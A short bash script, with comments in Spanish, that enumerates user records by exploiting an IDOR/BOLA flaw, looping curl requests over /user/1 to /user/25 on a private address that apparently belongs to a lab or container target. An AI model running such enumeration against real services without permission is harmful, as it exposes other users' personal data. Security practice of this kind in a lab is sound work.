#!/bin/bash
# Enumeracion de usuarios via IDOR/BOLA en el endpoint /user/<id>
# Uso: ./userenum.sh    (ajusta la IP si cambia)
# Requiere: curl y jq

for i in {1..25}; do
  curl -s -X GET http://172.17.0.2:12345/user/$i | jq
done
